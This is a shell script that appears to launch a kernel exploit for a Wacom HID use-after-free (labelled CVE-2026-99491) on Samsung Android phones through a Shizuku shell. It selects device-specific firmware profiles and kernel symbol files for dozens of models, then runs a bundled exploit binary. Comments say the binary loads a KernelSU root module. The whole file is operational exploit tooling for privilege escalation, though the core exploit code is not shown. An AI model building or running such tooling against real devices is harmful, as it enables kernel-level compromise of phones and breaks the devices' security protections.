#!/system/bin/sh
# CVE-2026-99491 (Wacom HID UAF) runner, executed through Shizuku shell.
set -eu

D=$(cd "$(dirname "$0")" && pwd)
cd "$D"
export TMPDIR="$D"

log() { echo "$*"; }

log "[*] CVE-2026-99491 (Wacom HID UAF)"
log "[*] uname=$(uname -r)"
log "[*] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"

if [ ! -x "$D/s26u_99491" ]; then
  log "FAIL=missing_binary"
  exit 1
fi
if [ ! -f "$D/99491_ksu_module.bin" ] && [ ! -f "$D/99491_ksu_module_6.1.bin" ]; then
  # Not fatal: s26u_99491 extracts the selected manager's KO at run
  # time; the bundled modules are only fallbacks.
  log "[*] no bundled fallback module staged; KO will be extracted from the selected manager"
fi

export CVE99491_KSUD_STAGE="$D/ksud"

# Resolve release (manual profile override or running kernel)
OVERRIDE="${CVE99491_RELEASE:-${CVE98260_RELEASE:-}}"
REL="$OVERRIDE"
if [ -z "$REL" ]; then
  REL=$(uname -r 2>/dev/null || echo "")
fi

pick_profile() {
  want="$1"
  # Manual selection by profile id (ProfileOption key, e.g. S926BXXSJEZK1)
  if [ -n "$want" ] && [ -f "$D/99491-profiles/${want}.profile" ]; then
    echo "$D/99491-profiles/${want}.profile"; return 0
  fi
  # 6.1.162-android14-11 is shared by SM-A556E and SM-S926B: use the model
  if [ -z "$OVERRIDE" ] && [ "$want" = "6.1.162-android14-11" ]; then
    MODEL="$(getprop ro.product.model 2>/dev/null || true)"
    DEVICE="$(getprop ro.product.device 2>/dev/null || true)"
    case "$MODEL $DEVICE" in
      *S926B*) [ -f "$D/99491-profiles/S926BXXSJEZK1.profile" ] && { echo "$D/99491-profiles/S926BXXSJEZK1.profile"; return 0; } ;;
    esac
  fi
  # exact release match (S926B is selected by profile id/model above)
  for f in "$D"/99491-profiles/*.profile; do
    [ -f "$f" ] || continue
    case "$f" in *S926BXXSJEZK1.profile) continue ;; esac
    R=$(grep '^release=' "$f" 2>/dev/null | head -n1 | cut -d= -f2- | tr -d '\r')
    if [ -n "$want" ] && [ "$R" = "$want" ]; then
      echo "$f"; return 0
    fi
  done
  # filename/model fallback
  case "$want" in
    *A366B*) [ -f "$D/99491-profiles/A366BXXSDDZK4.profile" ] && echo "$D/99491-profiles/A366BXXSDDZK4.profile" && return 0 ;;
    *A366E*) [ -f "$D/99491-profiles/A366EXXSDDZK4.profile" ] && echo "$D/99491-profiles/A366EXXSDDZK4.profile" && return 0 ;;
    *S741*) [ -f "$D/99491-profiles/S741USQS4AZL3.profile" ] && echo "$D/99491-profiles/S741USQS4AZL3.profile" && return 0 ;;
    *S942USQU7ZZLF*) [ -f "$D/99491-profiles/S942USQU7ZZLF.profile" ] && echo "$D/99491-profiles/S942USQU7ZZLF.profile" && return 0 ;;
    *S942*) [ -f "$D/99491-profiles/S942BXXU7ZZLC.profile" ] && echo "$D/99491-profiles/S942BXXU7ZZLC.profile" && return 0 ;;
    *S947USQU7ZZLF*) [ -f "$D/99491-profiles/S947USQU7ZZLF.profile" ] && echo "$D/99491-profiles/S947USQU7ZZLF.profile" && return 0 ;;
    *S947BXXU7ZZLF*) [ -f "$D/99491-profiles/S947BXXU7ZZLF.profile" ] && echo "$D/99491-profiles/S947BXXU7ZZLF.profile" && return 0 ;;
    *S947*) [ -f "$D/99491-profiles/S947BXXU7ZZLC.profile" ] && echo "$D/99491-profiles/S947BXXU7ZZLC.profile" && return 0 ;;
    *S948BXXS7BZL3*) [ -f "$D/99491-profiles/S948BXXS7BZL3.profile" ] && echo "$D/99491-profiles/S948BXXS7BZL3.profile" && return 0 ;;
    *S948BXXS4BZIG*) [ -f "$D/99491-profiles/S948BXXS4BZIG.profile" ] && echo "$D/99491-profiles/S948BXXS4BZIG.profile" && return 0 ;;
    *S948BXXU7ZZLF*) [ -f "$D/99491-profiles/S948BXXU7ZZLF.profile" ] && echo "$D/99491-profiles/S948BXXU7ZZLF.profile" && return 0 ;;
    *S948BXXU7ZZLC*) [ -f "$D/99491-profiles/S948BXXU7ZZLC.profile" ] && echo "$D/99491-profiles/S948BXXU7ZZLC.profile" && return 0 ;;
    *S948USQS7BZL5*) [ -f "$D/99491-profiles/S948USQS7BZL5.profile" ] && echo "$D/99491-profiles/S948USQS7BZL5.profile" && return 0 ;;
    *X230*) [ -f "$D/99491-profiles/X230XXS8CZL2.profile" ] && echo "$D/99491-profiles/X230XXS8CZL2.profile" && return 0 ;;
    *X920*) [ -f "$D/99491-profiles/X920XXSBEZK3.profile" ] && echo "$D/99491-profiles/X920XXSBEZK3.profile" && return 0 ;;
    *S9110*) [ -f "$D/99491-profiles/S9110ZHS8GZK4.profile" ] && echo "$D/99491-profiles/S9110ZHS8GZK4.profile" && return 0 ;;
    *S921USQS6EZK1*) [ -f "$D/99491-profiles/S921USQS6EZK1.profile" ] && echo "$D/99491-profiles/S921USQS6EZK1.profile" && return 0 ;;
    *S921USQU6EZIF*) [ -f "$D/99491-profiles/S921USQU6EZIF.profile" ] && echo "$D/99491-profiles/S921USQU6EZIF.profile" && return 0 ;;
    *S921U*) [ -f "$D/99491-profiles/S921USQU6EZIF.profile" ] && echo "$D/99491-profiles/S921USQU6EZIF.profile" && return 0 ;;
    *S928B*) [ -f "$D/99491-profiles/S928BXXS6EZK1.profile" ] && echo "$D/99491-profiles/S928BXXS6EZK1.profile" && return 0 ;;
    *A165F*) [ -f "$D/99491-profiles/A165FXXSCEZL2.profile" ] && echo "$D/99491-profiles/A165FXXSCEZL2.profile" && return 0 ;;
    *A245F*) [ -f "$D/99491-profiles/A245FXXSEGZK2.profile" ] && echo "$D/99491-profiles/A245FXXSEGZK2.profile" && return 0 ;;
    *S938BXXU5BYI3*) [ -f "$D/99491-profiles/S938BXXU5BYI3.profile" ] && echo "$D/99491-profiles/S938BXXU5BYI3.profile" && return 0 ;;
    *S938BXXUCDZIF*) [ -f "$D/99491-profiles/S938BXXUCDZIF.profile" ] && echo "$D/99491-profiles/S938BXXUCDZIF.profile" && return 0 ;;
    *S938B*) [ -f "$D/99491-profiles/S938BXXSEDZL1.profile" ] && echo "$D/99491-profiles/S938BXXSEDZL1.profile" && return 0 ;;
    *S942BXXS7BZL3*) [ -f "$D/99491-profiles/S942BXXS7BZL3.profile" ] && echo "$D/99491-profiles/S942BXXS7BZL3.profile" && return 0 ;;
    *S942USQS7BZL5*) [ -f "$D/99491-profiles/S942USQS7BZL5.profile" ] && echo "$D/99491-profiles/S942USQS7BZL5.profile" && return 0 ;;
    *S947USQS7BZL5*) [ -f "$D/99491-profiles/S947USQS7BZL5.profile" ] && echo "$D/99491-profiles/S947USQS7BZL5.profile" && return 0 ;;
    *S948NKSS7BZL5*) [ -f "$D/99491-profiles/S948NKSS7BZL5.profile" ] && echo "$D/99491-profiles/S948NKSS7BZL5.profile" && return 0 ;;
    *S948USQS7BZL3*) [ -f "$D/99491-profiles/S948USQS7BZL3.profile" ] && echo "$D/99491-profiles/S948USQS7BZL3.profile" && return 0 ;;
    *S948USQS7BZL5*) [ -f "$D/99491-profiles/S948USQS7BZL5.profile" ] && echo "$D/99491-profiles/S948USQS7BZL5.profile" && return 0 ;;
    *S948USQU7ZZLC*) [ -f "$D/99491-profiles/S948USQU7ZZLC.profile" ] && echo "$D/99491-profiles/S948USQU7ZZLC.profile" && return 0 ;;
    *S948NKSU7ZZLF*) [ -f "$D/99491-profiles/S948NKSU7ZZLF.profile" ] && echo "$D/99491-profiles/S948NKSU7ZZLF.profile" && return 0 ;;
    *S948USQU7ZZLF*) [ -f "$D/99491-profiles/S948USQU7ZZLF.profile" ] && echo "$D/99491-profiles/S948USQU7ZZLF.profile" && return 0 ;;
    *F971B*) [ -f "$D/99491-profiles/F971BXXS5AZL5.profile" ] && echo "$D/99491-profiles/F971BXXS5AZL5.profile" && return 0 ;;
    *F971USQS5AZL7*) [ -f "$D/99491-profiles/F971USQS5AZL7.profile" ] && echo "$D/99491-profiles/F971USQS5AZL7.profile" && return 0 ;;
    *F976B*) [ -f "$D/99491-profiles/F976BXXS5AZL5.profile" ] && echo "$D/99491-profiles/F976BXXS5AZL5.profile" && return 0 ;;
    6.1.162-android14-11) [ -f "$D/99491-profiles/SM-A556E.profile" ] && echo "$D/99491-profiles/SM-A556E.profile" && return 0 ;;
  esac
  return 1
}

pick_syms() {
  want="$1"
  # exact kernel_release header match
  for f in "$D"/99491-profiles/*.ko-syms.txt; do
    [ -f "$f" ] || continue
    R=$(grep '^# kernel_release:' "$f" 2>/dev/null | head -n1 | sed 's/^# kernel_release: *//' | tr -d '\r')
    if [ -n "$want" ] && [ "$R" = "$want" ]; then
      echo "$f"; return 0
    fi
  done
  # fallback generic
  if [ -f "$D/99491_ko-syms.txt" ]; then
    echo "$D/99491_ko-syms.txt"; return 0
  fi
  return 1
}

PROFILE=$(pick_profile "$REL" || true)
if [ -n "$PROFILE" ]; then
  export CVE99491_PROFILE="$PROFILE"
  log "[*] profile file=$PROFILE"
else
  log "[!] no 99491 profile matched ($REL); binary will use built-in/default profile"
fi

SYMS=""
if [ -n "$PROFILE" ] && [ -f "${PROFILE%.profile}.ko-syms.txt" ]; then
  SYMS="${PROFILE%.profile}.ko-syms.txt"
else
  SYMS=$(pick_syms "$REL" || true)
fi
if [ -n "$SYMS" ]; then
  export CVE99491_SYMS="$SYMS"
  log "[*] ko-syms file=$SYMS"
else
  log "FAIL=missing_ko_syms"
  exit 1
fi

# Module choice happens inside s26u_99491: it extracts the selected
# manager's KO for this device's KMI, falling back to the bundled
# 99491_ksu_module*.bin staged beside it (6.1 far-jump build for 6.1
# kernels). Do not force CVE99491_MODULE here (that would bypass
# dynamic extraction); export it yourself to force a specific file.
if [ -n "${CVE99491_MODULE:-}" ]; then
  log "[*] module override from environment: $CVE99491_MODULE"
fi

if [ -n "${CVE98260_RELEASE:-}" ]; then
  export CVE99491_RELEASE="$CVE98260_RELEASE"
fi

chmod 755 "$D/s26u_99491" 2>/dev/null || true
"$D/s26u_99491" 2>&1
rc=$?
if [ $rc -ne 0 ]; then
  log "FAIL=exploit_rc_$rc"
  exit "$rc"
fi
exit 0
